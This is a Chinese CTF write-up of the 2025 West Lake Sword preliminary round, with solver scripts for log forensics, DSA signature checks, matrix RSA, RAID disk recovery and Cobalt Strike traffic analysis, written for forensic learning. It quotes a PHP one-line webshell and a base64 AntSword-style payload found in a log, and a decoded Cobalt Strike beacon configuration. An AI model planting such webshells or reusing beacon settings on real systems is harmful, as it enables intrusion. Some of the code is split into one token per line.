<!-- 来源：https://bili33.top/posts/CTF-West-Lake-2025-Preliminary-round-Writeup ｜ 抓取：2026-10-13 17:48 ｜ 发布：2025-01-18 -->
# 【Volcania】第八届西湖论剑·网络安全大会初赛Writeup | GamerNoTitle

> 赛事：2025西湖论剑 ｜ 方向：collections ｜ 原文：https://bili33.top/posts/CTF-West-Lake-2025-Preliminary-round-Writeup
> 发布日期：2025-01-18 ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

NOTE 我猜你是那种下载文件夹里一堆“西湖论剑附件”，16:00的时候看着自己的排名发现自己论剑论了个寂寞的玩家

NOTE

我猜你是那种下载文件夹里一堆“西湖论剑附件”，16:00的时候看着自己的排名发现自己论剑论了个寂寞的玩家

## [DS] easydatalog | @Luminoria | 未出

请你对附件中的日志文件进行分析，找出“张三”的身份证号和手机号，譬如其身份证号是119795199308186673，手机号是73628276413，则提交的flag为“119795199308186673_73628276413”。

请你对附件中的日志文件进行分析，找出“张三”的身份证号和手机号，譬如其身份证号是119795199308186673，手机号是73628276413，则提交的flag为“119795199308186673_73628276413”。

打开附件，发现error.log体积比较大，里面有很多的内容

204行发现一句话木马 <?php eval($_POST[1]);?>

204行发现一句话木马 <?php eval($_POST[1]);?>

252行及后面发现多行b64编码内容，且每个的内容不一样 @ eval ( @ base64_decode ($_POST[ 'lc134a7d99e04f' ])); & lc134a7d99e04f = QGluaV9zZXQoImRpc3BsYXlfZXJyb3JzIiwgIjAiKTtAc2V0X3RpbWVfbGltaXQoMCk7JG9wZGlyPUBpbmlfZ2V0KCJvcGVuX2Jhc2VkaXIiKTtpZigkb3BkaXIpIHskb2N3ZD1kaXJuYW1lKCRfU0VSVkVSWyJTQ1JJUFRfRklMRU5BTUUiXSk7JG9wYXJyPXByZWdfc3BsaXQoYmFzZTY0X2RlY29kZSgiTHp0OE9pOD0iKSwkb3BkaXIpO0BhcnJheV9wdXNoKCRvcGFyciwkb2N3ZCxzeXNfZ2V0X3RlbXBfZGlyKCkpO2ZvcmVhY2goJG9wYXJyIGFzICRpdGVtKSB7aWYoIUBpc193cml0YWJsZSgkaXRlbSkpe2NvbnRpbnVlO307JHRtZGlyPSRpdGVtLiIvLjVkZDljZWVhMyI7QG1rZGlyKCR0bWRpcik7aWYoIUBmaWxlX2V4aXN0cygkdG1kaXIpKXtjb250aW51ZTt9JHRtZGlyPXJlYWxwYXRoKCR0bWRpcik7QGNoZGlyKCR0bWRpcik7QGluaV9zZXQoIm9wZW5fYmFzZWRpciIsICIuLiIpOyRjbnRhcnI9QHByZWdfc3BsaXQoIi9cXFxcfFwvLyIsJHRtZGlyKTtmb3IoJGk9MDskaTxzaXplb2YoJGNudGFycik7JGkrKyl7QGNoZGlyKCIuLiIpO307QGluaV9zZXQoIm9wZW5fYmFzZWRpciIsIi8iKTtAcm1kaXIoJHRtZGlyKTticmVhazt9O307O2Z1bmN0aW9uIGFzZW5jKCRvdXQpe3JldHVybiBAYmFzZTY0X2VuY29kZSgkb3V0KTt9O2Z1bmN0aW9uIGFzb3V0cHV0KCl7JG91dHB1dD1vYl9nZXRfY29udGVudHMoKTtvYl9lbmRfY2xlYW4oKTtlY2hvICI4YyIuImJhNSI7ZWNobyBAYXNlbmMoJG91dHB1dCk7ZWNobyAiMWRkZGVjIi4iZjM1YzE5Ijt9b2Jfc3RhcnQoKTt0cnl7JEQ9ZGlybmFtZSgkX1NFUlZFUlsiU0NSSVBUX0ZJTEVOQU1FIl0pO2lmKCREPT0iIikkRD1kaXJuYW1lKCRfU0VSVkVSWyJQQVRIX1RSQU5TTEFURUQiXSk7JFI9InskRH0JIjtpZihzdWJzdHIoJEQsMCwxKSE9Ii8iKXtmb3JlYWNoKHJhbmdlKCJDIiwiWiIpYXMgJEwpaWYoaXNfZGlyKCJ7JEx9OiIpKSRSLj0ieyRMfToiO31lbHNleyRSLj0iLyI7fSRSLj0iCSI7JHU9KGZ1bmN0aW9uX2V4aXN0cygicG9zaXhfZ2V0ZWdpZCIpKT9AcG9zaXhfZ2V0cHd1aWQoQHBvc2l4X2dldGV1aWQoKSk6IiI7JHM9KCR1KT8kdVsibmFtZSJdOkBnZXRfY3VycmVudF91c2VyKCk7JFIuPXBocF91bmFtZSgpOyRSLj0iCXskc30iO2VjaG8gJFI7O31jYXRjaChFeGNlcHRpb24gJGUpe2VjaG8gIkVSUk9SOi8vIi4kZS0 + 2V0TWVzc2FnZSgpO307YXNvdXRwdXQoKTtkaWUoKTs =

252行及后面发现多行b64编码内容，且每个的内容不一样

```
@
eval
(
@
base64_decode
($_POST[
'lc134a7d99e04f'
]));
&
lc134a7d99e04f
=
QGluaV9zZXQoImRpc3BsYXlfZXJyb3JzIiwgIjAiKTtAc2V0X3RpbWVfbGltaXQoMCk7JG9wZGlyPUBpbmlfZ2V0KCJvcGVuX2Jhc2VkaXIiKTtpZigkb3BkaXIpIHskb2N3ZD1kaXJuYW1lKCRfU0VSVkVSWyJTQ1JJUFRfRklMRU5BTUUiXSk7JG9wYXJyPXByZWdfc3BsaXQoYmFzZTY0X2RlY29kZSgiTHp0OE9pOD0iKSwkb3BkaXIpO0BhcnJheV9wdXNoKCRvcGFyciwkb2N3ZCxzeXNfZ2V0X3RlbXBfZGlyKCkpO2ZvcmVhY2goJG9wYXJyIGFzICRpdGVtKSB7aWYoIUBpc193cml0YWJsZSgkaXRlbSkpe2NvbnRpbnVlO307JHRtZGlyPSRpdGVtLiIvLjVkZDljZWVhMyI7QG1rZGlyKCR0bWRpcik7aWYoIUBmaWxlX2V4aXN0cygkdG1kaXIpKXtjb250aW51ZTt9JHRtZGlyPXJlYWxwYXRoKCR0bWRpcik7QGNoZGlyKCR0bWRpcik7QGluaV9zZXQoIm9wZW5fYmFzZWRpciIsICIuLiIpOyRjbnRhcnI9QHByZWdfc3BsaXQoIi9cXFxcfFwvLyIsJHRtZGlyKTtmb3IoJGk9MDskaTxzaXplb2YoJGNudGFycik7JGkrKyl7QGNoZGlyKCIuLiIpO307QGluaV9zZXQoIm9wZW5fYmFzZWRpciIsIi8iKTtAcm1kaXIoJHRtZGlyKTticmVhazt9O307O2Z1bmN0aW9uIGFzZW5jKCRvdXQpe3JldHVybiBAYmFzZTY0X2VuY29kZSgkb3V0KTt9O2Z1bmN0aW9uIGFzb3V0cHV0KCl7JG91dHB1dD1vYl9nZXRfY29udGVudHMoKTtvYl9lbmRfY2xlYW4oKTtlY2hvICI4YyIuImJhNSI7ZWNobyBAYXNlbmMoJG91dHB1dCk7ZWNobyAiMWRkZGVjIi4iZjM1YzE5Ijt9b2Jfc3RhcnQoKTt0cnl7JEQ9ZGlybmFtZSgkX1NFUlZFUlsiU0NSSVBUX0ZJTEVOQU1FIl0pO2lmKCREPT0iIikkRD1kaXJuYW1lKCRfU0VSVkVSWyJQQVRIX1RSQU5TTEFURUQiXSk7JFI9InskRH0JIjtpZihzdWJzdHIoJEQsMCwxKSE9Ii8iKXtmb3JlYWNoKHJhbmdlKCJDIiwiWiIpYXMgJEwpaWYoaXNfZGlyKCJ7JEx9OiIpKSRSLj0ieyRMfToiO31lbHNleyRSLj0iLyI7fSRSLj0iCSI7JHU9KGZ1bmN0aW9uX2V4aXN0cygicG9zaXhfZ2V0ZWdpZCIpKT9AcG9zaXhfZ2V0cHd1aWQoQHBvc2l4X2dldGV1aWQoKSk6IiI7JHM9KCR1KT8kdVsibmFtZSJdOkBnZXRfY3VycmVudF91c2VyKCk7JFIuPXBocF91bmFtZSgpOyRSLj0iCXskc30iO2VjaG8gJFI7O31jYXRjaChFeGNlcHRpb24gJGUpe2VjaG8gIkVSUk9SOi8vIi4kZS0
+
2V0TWVzc2FnZSgpO307YXNvdXRwdXQoKTtkaWUoKTs
=
```

让Gemini写了个提取数据的东西

```
import
 re

def
 extract_and_exclude_data
(log_file, save_file):

 """

 从日志文件中提取特定的 mod_dumpio 数据，并排除指定的 HTTP 头。

 Args:

 log_file: 日志文件路径。

 """

 excluded_headers 
=
 [

 r
'
^\d
+
\s
+
bytes
\s
+
Cache-Control: no-cache
\\
r
\\
n
$
'
,

 r
'
^\d
+
\s
+
bytes
\s
+
Upgrade-Insecure-Requests: 1
\\
r
\\
n
$
'
,

 r
'
^\d
+
\s
+
bytes
\s
+
User-Agent: 
.
*
\\
r
\\
n
$
'
,

 r
'
^\d
+
\s
+
bytes
\s
+
Accept: 
.
*
\\
r
\\
n
$
'
,

 r
'
^\d
+
\s
+
bytes
\s
+
Accept-Encoding: 
.
*
\\
r
\\
n
$
'
,

 r
'
^\d
+
\s
+
bytes
\s
+
Accept-Language: 
.
*
\\
r
\\
n
$
'
,

 r
'
^\d
+
\s
+
bytes
\s
+
\\
r
\\
n
$
'
,

 ]

 all_data 
=
 []

 try
:

 with
 open
(log_file, 
'r'
, 
encoding
=
'utf-8'
, 
errors
=
'ignore'
) 
as
 f:

 for
 line 
in
 f:

 match_in 
=
 re.search(
r
'
mod_dumpio:
\s
+
dumpio_in 
\(
data-HEAP
\)
:
\s
+
(.
*
)
'
, line)

 match_out 
=
 re.search(
r
'
mod_dumpio:
\s
+
dumpio_out 
\(
data-HEAP
\)
:
\s
+
(.
*
)
'
, line)

 if
 match_in:

 data 
=
 match_in.group(
1
).strip()

 # 排除 HTTP 头

 if
 not
 any
(re.match(header, data) 
for
 header 
in
 excluded_headers):

 all_data.append(data)

 if
 match_out:

 data 
=
 match_out.group(
1
).strip()

 # 排除 HTTP 头

 if
 not
 any
(re.match(header, data) 
for
 header 
in
 excluded_headers):

 all_data.append(data)

 except
 FileNotFoundError
:

 print
(
f
"错误：找不到文件 
{
log_file
}
"
)

 except
 Exception
 as
 e:

 print
(
f
"发生错误: 
{
e
}
"
)

 with
 open
(save_file, 
"w"
) 
as
 f:

 f.write(
"
\n
"
.join(all_data))

if
 __name__
 ==
 "__main__"
:

 log_file 
=
 "easydatalog/error.log"

 save_file 
=
 "easydatalog/data.txt"

 extract_and_exclude_data(log_file, save_file)
```

然后在提取的文件发现有压缩包（经典504B）

```
504B03041400090063000F8D89592C31EE3BC7050000DF08000008000B00646174612E63737601990700010041450308004D309B474306B8F7C480DF78F2D4E51942F6544FD871D917C99C72175CF3FB5D835C98BB629CEDEDD8CEFDBD663BCA497B2587FAA6AC5FF51A5809C3338FCBC92661921D6F34AE7CEB1E8AB1BAA5ED20BF1A29854EBCF412C5B25F91D3DB68C8E1C69D992566818A464DD0AB71B39F20ED802DBB2FD08F2C2E132E89F84F0497217890B9BE3568A94658E518F45119D538707A61132640B4FCAB9AE27CD4E0EF43AF835F2F79E780E56270893E5CF1DD93186FEE3EF667FDCE145551B08D6A89651D664C9F3E8F8B63192B8AD16B2D0EE1E66A35B0705667DE4FDF78CD0978849CC7E9E443E37F56D941F6D852B64DCFC51A6B23E8768CBBACD2275E15CF4E84E853EF5DC283ED554FD1671D504AB46224B941B01264170A770AA5812B139FECEF658F7D243F952371405A4EE6C4BEF3C2F1C253F6A15B62614903281971D46CD0C529D741E46EEA081E0DE8807F1CA1F4C66A682D7B8B12B807CFA3D1CAE01FAE10BA07DD2994946595FE8BFAA262BDD586C514E709ACABA4DAEA99E7BBBFBC90E429F715EF4CCFDEB0F2E6700E4C2E71182D5173F28DAF4A6CDEFAC852E87D0BC04663A707A5280F80B21182216EDD833CCAC53E3B781B8C220D22DFC4D6D29826C8831007D172E0682B161562248E966ABF440A4042D3F7491DBD89C018E508673B496AB76F430C5271AC28FAA350EC87EDA0901015E33131A522F6EF49DDE30930D06D35F9354BC396A79791E4863C837F1172C7216C47BE70B740949DAB0BADC4C1A0CB1258917B9A557FB4CC4F398A3B1D804C30475683E1AFAECCFA15AAD6E00FBC76E2AC5E48BB67F2F36841E1E19919C2480CFFF0F724970195D397443B2C27A3266559B2ED65D4021317DE10791FCF581D5967E61D62016A56872259706E67CFD12C34E11884006B4698AA1CC2CAAF5007490F615A0EF3DC274D10FFB58069669ED0899A7A03FAEE813D0AA95676AC5806FAAB478FDD00D3BC3779AF308F5F0938AAF8051BB13FDBF09084352714C0A33DD2B6A2660414C0CCF09023864841491FCD0706C8F85D0F9D6EE13B08F1DE91DF0253F0B4AD1C9A7CDF04EC5710BD2B13349AC7D3F487FB610BFD4C8AE26D2A76FAB40F50A5D31769BDAEBC1E80D50949FB133AEBE4AA72A52EE6DF5EA22261EB4CD41A74EFF3A3609E544B8F1C6F0822B5BBC5C7358629696C1C690FD6E646A97ACC0BBFE2E50C57DA09F03C6AB6FBD33A667464924DAD4B8A33D01C7F0202534D41CE794CD3D0C9BB543904A185375114BB9E959693790A910ADAC4305D1FD1457381B65D89952D05A301937DA3733579ED2C89A45895E31070CF8A0891946FBEEF0AC09CF8D8A43661DA8E3AA4B262EF98999425CE3D5587FD56BCEDA2661677A3E0AB5ED0662DF73CA48C2DF77935B0DD1A70A24D3825791AC7EC3B803DEF15C13625A287574BA000B079943A976A29C9727065E4D1A7DA0C819BDEC0BD4919AD8BC0B538A106018BFE2C66E51797ADCAE08E5CC7B485329D2DE1BE78760E4DFEF6B52025F07BC1DF8A41522C14B1294585A96C0E25270B4314E43C396CB374007A33324EE3DDF31C85341F67C85173CC85086BF7FD390D3F6DAA2240641F5F200F9B5D6BE28FA14A480A71C26817573D7FCC29210A29A7FB216774D558354C8DCF7D2AF8B4D04247E57D5F7F84641138FE72CD672B3A873A9435DDE629C842A53F7EF06C9FD3FA49729099E58D1FB9B0597CD88A9031F295765E46BFC640D6D570D0B22FF2095F1EBFDEB8B51A0B9C39DB6F18259BFE9EA92E89B7D7917A8220998818203D6397B6B5F66CC6A02C3EE51AF08536F1C4F59DF3893738C7A59703D3FDE6B6CD26BA95FF291D1E955D89092DCCACD5DF9F62C0130BC1778268E7ACA62B7D56ECA0A3E2D4BD03D29D25371C01349F35108125E1748EE33822B6BF7B3F51EF25579F2AF454E7CF29EC441AB03E53C4C874B361029B9BB2D4126C310EDABCA3C93A8E4CDBFEC3CB79A16C89AFC9A2281B61BEFA189987B2F3D8D3F83833FA5AEEC7AF53E8D56D83D2B2D73DEE5BC624F0CDE21C622CA6B5AC58417DA9AE5C5BA60EA6ECFF8562C65512CD33504B07082C31EE3BC7050000DF080000504B01021F001400090063000F8D89592C31EE3BC7050000DF08000008002F000000000000002000000000000000646174612E6373760A00200000000000010018003A86F4621E4ADB01484F147E1E4ADB01484F147E1E4ADB010199070001004145030800504B0506000000000100010065000000080600000000
```

压缩包存在密码，且不是伪加密，还有个图片，然后没头绪了

## [DS] DSASignatureData | @Luminoria

请你对附件中的流量文件进行分析，在该流量里有一些个人信息数据。附件中还有一份个人信息的签名数据 data-sign.csv（其中签名算法采用 DSA，哈希算法采用 SHA256）和一组公钥文件（位于 public 文件夹中，文件名格式为 public-XXXX.pem，其中 XXXX 为 userid 左侧补零至四位数，即个人用户对应的公钥文件）。由于数据可能在传输过程中被篡改过，因此需要你进行签名验证，验证数据是否被篡改。找出被篡改过的个人信息数据并保存到新的 csv 文件中（文件编码 utf-8，文件格式和 data.csv 保持一致），并将该文件上传至该题的校验平台（在该校验平台里可以下载该题的示例文件 example.csv，可作为该题的格式参考），校验达标即可拿到 flag。

请你对附件中的流量文件进行分析，在该流量里有一些个人信息数据。附件中还有一份个人信息的签名数据 data-sign.csv（其中签名算法采用 DSA，哈希算法采用 SHA256）和一组公钥文件（位于 public 文件夹中，文件名格式为 public-XXXX.pem，其中 XXXX 为 userid 左侧补零至四位数，即个人用户对应的公钥文件）。由于数据可能在传输过程中被篡改过，因此需要你进行签名验证，验证数据是否被篡改。找出被篡改过的个人信息数据并保存到新的 csv 文件中（文件编码 utf-8，文件格式和 data.csv 保持一致），并将该文件上传至该题的校验平台（在该校验平台里可以下载该题的示例文件 example.csv，可作为该题的格式参考），校验达标即可拿到 flag。

这道题目的重点是如何从流量包中筛选并提取出需要的数据，所有的数据都是以十六进制数据流的方式呈现的

而且还得注意保留用户请求路径，因为包含了userid的参数

所有总体的思路变成了这样

```
graph
 LR

A
[
使用tshark提取数据
]
 -->
 B
[
简单的数据格式处理
]

B 
-->
 C
[
数据提取
]

C 
-->
 D
[
数据去重
]

D 
-->
 E
[
计算签名
]

E 
-->
 F
[
验证签名
]

F 
-->
 G
[
将签名不通过的用户信息保存到新的csv文件
]
```

接着就写了这样的脚本来一把梭

```
import
 os

import
 csv

import
 json

import
 base64

from
 tqdm 
import
 tqdm

from
 Crypto.PublicKey 
import
 DSA

from
 Crypto.Signature 
import
 DSS

from
 Crypto.Hash 
import
 SHA256

from
 binascii 
import
 unhexlify

def
 verify_signature
(public_key, data, signature_b64):

 # 将 Base64 编码的签名转换为字节

 signature 
=
 base64.b64decode(signature_b64)

 

 # 哈希计算

 h 
=
 SHA256
.new(data.encode(
'utf-8'
))

 

 # 创建 DSA 验证对象

 verifier 
=
 DSS
.new(public_key, 
'fips-186-3'
)

 

 try
:

 # 验证签名

 verifier.verify(h, signature)

 return
 True

 except
 ValueError
:

 # 如果签名验证失败，则返回 False

 return
 False

def
 load_public_key
(userid):

 public_key_filename 
=
 f
"public/public-
{
userid
:04d
}
.pem"
 # 补齐前导 0

 with
 open
(public_key_filename, 
'r'
) 
as
 f:

 public_key 
=
 DSA
.import_key(f.read())

 return
 public_key

def
 parse_hex_data
(hex_data):

 decoded_data 
=
 unhexlify(hex_data.replace(
"
\n
"
, 
""
)) 
# 将 hex 转换为字节

 json_data 
=
 decoded_data.decode(
'utf-8'
)

 return
 json.loads(json_data) 
# 转换为字典格式

def
 read_signatures
(sign_file):

 with
 open
(sign_file, 
'r'
) 
as
 f:

 reader 
=
 csv.DictReader(f)

 return
 {row[
'username'
]: row 
for
 row 
in
 reader}

def
 generate_sign_csv
(results, output_file):

 # 排序

 sorted_results 
=
 sorted
(results, 
key
=lambda
 x: x[
'username'
])

 

 # 写入 CSV 文件

 with
 open
(output_file, 
'w'
, 
newline
=
''
, 
encoding
=
'utf-8'
) 
as
 f:

 fieldnames 
=
 [
'username'
, 
'name_signature'
, 
'idcard_signature'
, 
'phone_signature'
]

 writer 
=
 csv.DictWriter(f, 
fieldnames
=
fieldnames)

 writer.writeheader()

 

 for
 row 
in
 sorted_results:

 writer.writerow(row)

# tshark 提取

os.popen(
"tshark -r data.pcapng -Y 'http.request.uri matches 
\"
/?userid=[0-9]{1,4}
\"
' -T fields -e http.request.method -e http.file_data >> data.txt"
).read()

# 删除成功的数据返回行

result 
=
 []

with
 open
(
"data.txt"
) 
as
 f:

 lines 
=
 f.readlines()

for
 line 
in
 lines:

 if
 "7b226d657373616765223a225c75363061385c75353364315c75393030315c75373638345c75363537305c75363336655c75356466325c75363361355c75363533365c7566663031227d"
 in
 line: 
# 成功提示，要去掉

 pass

 else
:

 result.append(line.replace(
"
\t
"
, 
" "
))

# 去除重复数据

unique_results 
=
 {}

with
 open
(
"result.txt"
, 
"w"
) 
as
 f:

 for
 line 
in
 result:

 line_data 
=
 line.split(
" "
)

 userid 
=
 int
(line_data[
0
].replace(
"/?userid="
, 
""
))

 if
 userid 
not
 in
 unique_results:

 unique_results[userid] 
=
 line.strip()

 

 # 将去重后的结果写入文件

 f.write(
"
\n
"
.join(unique_results.values()))

# 进行数据签名并验证

signatures 
=
 read_signatures(
"data-sign.csv"
)

results 
=
 []

for
 line 
in
 tqdm(unique_results.values()):

 line_data 
=
 line.split(
" "
)

 userid 
=
 int
(line_data[
0
].replace(
"/?userid="
, 
""
))

 userdata 
=
 line_data[
1
].replace(
"
\n
"
, 
""
)

 user_dict 
=
 parse_hex_data(userdata)

 

 # 获取对应的公钥

 public_key 
=
 load_public_key(userid)

 

 # 验证各个字段的签名

 name_valid 
=
 verify_signature(public_key, user_dict[
'name'
], signatures[
str
(userid)][
'name_signature'
])

 idcard_valid 
=
 verify_signature(public_key, user_dict[
'idcard'
], signatures[
str
(userid)][
'idcard_signature'
])

 phone_valid 
=
 verify_signature(public_key, user_dict[
'phone'
], signatures[
str
(userid)][
'phone_signature'
])

 if
 not
 (name_valid 
and
 idcard_valid 
and
 phone_valid):

 results.append({

 'username'
: userid,

 'name_signature'
: user_dict[
'name'
],

 'idcard_signature'
: user_dict[
'idcard'
],

 'phone_signature'
: user_dict[
'phone'
],

 })

 

# 生成csv

generate_sign_csv(results, 
'sign.csv'
)
```

将保存的sign.csv上传到验证服务器就得到flag了

## [Crypto] matrixRSA | @KeqingMoe

要高位爆破搞pq，M是矩阵，普通rsa是标量，并且找到了对应的论文

https://www.gcsu.edu/sites/files/page-assets/node-808/attachments/pangia.pdf - A Matrix Extension of the RSA Cryptosystem

https://www.gcsu.edu/sites/files/page-assets/node-808/attachments/pangia.pdf - A Matrix Extension of the RSA Cryptosystem

phi 换成这个，把标量看成1*1矩阵的话，代进去论文这个式子就会发现就是普通的φ(n)，这篇论文是对RSA的一个推广

```
import
 random

import
 string

from
 Crypto.Util.number 
import
 *

n 
=
 132298777672085547096511087266255066285502135020124093900452138262993155381766816424955849796168059204379325075568094431259877923353664926875986223020472585645919414821322880213299188157427622804140996898685564075484754918339670099806186873974594139182324884620018780943630196754736972805036038798946726414009

p4 
=
 9707529668721508094878754383636813058761407528950189013789315732447048631740849315894253576415843631107370002912949379757275

e 
=
 65537

pbits 
=
 512

kbits 
=
 pbits 
-
 p4.nbits()

p4 
=
 p4 
<<
 kbits

PR
.
<
x
>
 =
 PolynomialRing(Zmod(n))

f 
=
 x 
+
 p4

roots 
=
 f.small_roots(
X
 =
 2
 ^
 kbits, 
beta
 =
 0.4
)

p 
=
 p4 
+
 int
(roots[
0
])

q 
=
 n 
/
 p

gp 
=
 (p 
^
 3
 -
 p 
^
 2
) 
*
 (p 
^
 3
 -
 p) 
*
 (p 
^
 3
 -
 1
)

gq 
=
 (q 
^
 3
 -
 q 
^
 2
) 
*
 (q 
^
 3
 -
 q) 
*
 (q 
^
 3
 -
 1
)

g 
=
 gp 
*
 gq

e 
=
 65537

d 
=
 inverse_mod(e, g)

data 
=
 [

 [

 130700952989014311434434028098810412089294728270156705618326733322297465714495704072159530618655340096705383710304658044991149662060657745933090473082775425812641300964472543605460360640675949447837208449794830578184968528547366608180085787382376536622136035364815331037493098283462540849880674541138443271941
,

 71108771421281691064141020659106224750236412635914570166893031318860027728093402453305986361330527563506168063047627979831630830003190075818824767924892107148560048725155587353683119195901991465464478196049173060097561821877061015587704803006499153902855903286456023726638247758665778434728734461065079337757
,

 67999998657112350704927993584783146575182096185020115836188544590466205688442741039622382576899587857972463337900200038021257164640987281308471100297698062626107380871262596623736773815445544153508352926374272336154553916204320257697068627063236060520725376727528604938949588845448940836430120015498687885615

 ],

 [

 23893343854815011808020457237095285782125931083991537368666368653089096539223297567339111502968295914745423286070638369517207554770793304994639155083818859208362057394004419565231389473766857235749279110546079776040193183912062870294579472815588333047561915280189529367474392709554971446978468118280633281993
,

 9711323829269829751519177755915164402658693668631868499383945203627197171508441332211907278473276713066275283973856513580205808517918096017699122954464305556795300874005627001464297760413897074044080665941802588680926430030715299713241442313300920463145903399054123967914968894345491958980945927764454159601
,

 44904507975955275578858125671789564568591470104141872573541481508697254621798834910263012676346204850278744732796211742615531019931085695420000582627144871996018850098958417750918177991375489106531511894991744745328626887250694950153424439172667977623425955725695498585224383607063387876414273539268016177401

 ],

 [

 67805732998935098446255672500407441801838056284635701147853683333480924477835278030145327818330916280792499177503535618310624546400536573924729837478349680007368781306805363621196573313903080315513952415535369016620873765493531188596985587834408434835281527678166509365418905214174034794683785063802543354572
,

 13486048723056269216825615499052563411132892702727634833280269923882908676944418624902325737619945647093190397919828623788245644333036340084254490542292357044974139884304715033710988658109160936809398722070125690919829906642273377982021120160702344103998315875166038849942426382506293976662337161520494820727
,

 95932690738697024519546289135992512776877884741458439242887603021792409575448192508456813215486904392440772808083658410285088451086298418303987628634150431725794904656250453314950126433260613949819432633322599879072805834951478466009343397728711205498602927752917834774516505262381463414617797291857077444676

 ]

]

C 
=
 Matrix(Zmod(n), data)

M 
=
 C 
^
 d

m 
=
 []

for
 row 
in
 M:

 for
 val 
in
 row:

 m.append(long_to_bytes(
int
(val)))

flag 
=
 b
''
.join(m).decode(
'utf-8'
)

print
(flag)
```

用sage跑出来就得到flag了

## [MISC] 糟糕的磁盘 | @Luminoria | 赛后出

Oops！你能找到磁盘中的秘密吗？

Oops！你能找到磁盘中的秘密吗？

### 赛中

发现有RAID头，所以用R-Studio打开，发现在 uGZ85OzT.img 文件里面有一个图片

图片是下面这张（没错它就是下面是空的）

一开始以为是类似于谷歌亲儿子的那个截图漏洞，用acropalypse，结果发现出不来，然后没头绪了，下一题！

### 赛后

事实证明，R-Studio提取的文件是错的，换了UFS Explorer就能出来

将五个文件拖进去，在左边能够看到重建后的磁盘，点开发现里面有一个图片和一个secret文件，都提取出来

发现secret文件是经典10MB，大概率是Vera的磁盘文件了，但是Vera的磁盘是有加密的，图片的名字又是key，所以图片应该是这个磁盘的密钥

加载后挂载，能看到里面有flag文件，然后就得到flag了 DASCTF{R41D_4ND_D15K_M4573R}

## [MISC] CSCS | @Luminoria | 未出

CS? CS! Playing CS with me XD

CS? CS! Playing CS with me XD

NOTE 第一次搞CobaltStrike流量分析，尽力了😭

NOTE

第一次搞CobaltStrike流量分析，尽力了😭

### 赛中

参考文献： https://www.freebuf.com/articles/network/407982.html

一开始以为真的是分析Counter-Strike的流量包，但是后来发现应该是CobaltStrike

看HTTP协议，可以看到第一个心跳包（ID 147）

分析握手包用这个 https://github.com/minhangxiaohui/CSthing/blob/master/1768_v0_0_8/1768.py

保存后分析CS的信息如下

```
xorkey(chain): 
0x
6dc452ff

length: 
0x
040400c9

xorkey 
b
'.'
 2e

0x
0001
 payload 
type
 0x
0001
 0x
0002
 0
 windows
-
beacon_http
-
reverse_http

0x
0002
 port 
0x
0001
 0x
0002
 12345

0x
0003
 sleeptime 
0x
0002
 0x
0004
 60000

0x
0004
 maxgetsize 
0x
0002
 0x
0004
 1048576

0x
0005
 jitter 
0x
0001
 0x
0002
 0

0x
0007
 publickey 
0x
0003
 0x
0100
 30819e300d06092a864886f70d010101050003818c00308188028180525e1781f2f02d132a7818a6d269baddbf39352c8d20290ec2294fbe4d77e6549ef4766d8b0e1620000adfbd7aff99cd72f05623eb0def202265cf631dd895acd5e981da8424c03a295895c8194a31641f2eecd5a8715ca89cdbf9433c5d437538767666c3bdb0f8629555375b574fe408a94ae82f92960085d416374f1654b302030100010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000

0x
0008
 server,get
-
uri 
0x
0003
 0x
0100
 '10.11.4.3,/cm'

0x
0043
 DNS_STRATEGY
 0x
0001
 0x
0002
 0

0x
0044
 DNS_STRATEGY_ROTATE_SECONDS
 0x
0002
 0x
0004
 -
1

0x
0045
 DNS_STRATEGY_FAIL_X
 0x
0002
 0x
0004
 -
1

0x
0046
 DNS_STRATEGY_FAIL_SECONDS
 0x
0002
 0x
0004
 -
1

0x
000e
 SpawnTo 
0x
0003
 0x
0010
 'ªï³±Ký¦
\x03\x1e
@
\x89
ã
\x93\t
<X'

0x
001d
 spawnto_x86 
0x
0003
 0x
0040
 '%windir%
\\
syswow64
\\
rundll32.exe'

0x
001e
 spawnto_x64 
0x
0003
 0x
0040
 '%windir%
\\
sysnative
\\
rundll32.exe'

0x
001f
 CryptoScheme 
0x
0001
 0x
0002
 0

0x
001a
 get
-
verb 
0x
0003
 0x
0010
 'GET'

0x
001b
 post
-
verb 
0x
0003
 0x
0010
 'POST'

0x
001c
 HttpPostChunk 
0x
0002
 0x
0004
 0

0x
0025
 license
-
id
 0x
0002
 0x
0004
 1234567890
 Stats uniques 
->
 ips
/
hostnames: 
298
 publickeys: 
236

0x
0026
 bStageCleanup 
0x
0001
 0x
0002
 0

0x
0027
 bCFGCaution 
0x
0001
 0x
0002
 0

0x
0009
 useragent 
0x
0003
 0x
0100
 'Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; WOW64; Trident/5.0; MALCJS)'

0x
000a
 post
-
uri 
0x
0003
 0x
0040
 '/submit.php'

0x
000b
 Malleable_C2_Instructions 
0x
0003
 0x
0100

 Transform Input: [
7
:Input,
4
]

 Print

0x
000c
 http_get_header 
0x
0003
 0x
0200

 Build Metadata: [
7
:Metadata,
3
,
6
:Cookie]

 BASE64

 Header Cookie

0x
000d
 http_post_header 
0x
0003
 0x
0200

 Const_header Content
-
Type: application
/
octet
-
stream

 Build SessionId: [
7
:SessionId,
5
:
id
]

 Parameter 
id

 Build Output: [
7
:Output,
4
]

 Print

0x
0036
 HostHeader 
0x
0003
 0x
0080
 (
NULL
 ...
)

0x
0032
 UsesCookies 
0x
0001
 0x
0002
 1

0x
0023
 proxy_type 
0x
0001
 0x
0002
 2
 IE
 settings

0x
003a
 TCP_FRAME_HEADER
 0x
0003
 0x
0080
 '
\x00\x04
'

0x
0039
 SMB_FRAME_HEADER
 0x
0003
 0x
0080
 '
\x00\x04
'

0x
0037
 EXIT_FUNK
 0x
0001
 0x
0002
 0

0x
0028
 killdate 
0x
0002
 0x
0004
 0

0x
0029
 textSectionEnd 
0x
0002
 0x
0004
 0

0x
002b
 process
-
inject
-
start
-
rwx 
0x
0001
 0x
0002
 64
 PAGE_EXECUTE_READWRITE

0x
002c
 process
-
inject
-
use
-
rwx 
0x
0001
 0x
0002
 64
 PAGE_EXECUTE_READWRITE

0x
002d
 process
-
inject
-
min_alloc 
0x
0002
 0x
0004
 0

0x
002e
 process
-
inject
-
transform
-
x86 
0x
0003
 0x
0100
 (
NULL
 ...
)

0x
002f
 process
-
inject
-
transform
-
x64 
0x
0003
 0x
0100
 (
NULL
 ...
)

0x
0035
 process
-
inject
-
stub 
0x
0003
 0x
0010
 (
NULL
 ...
)

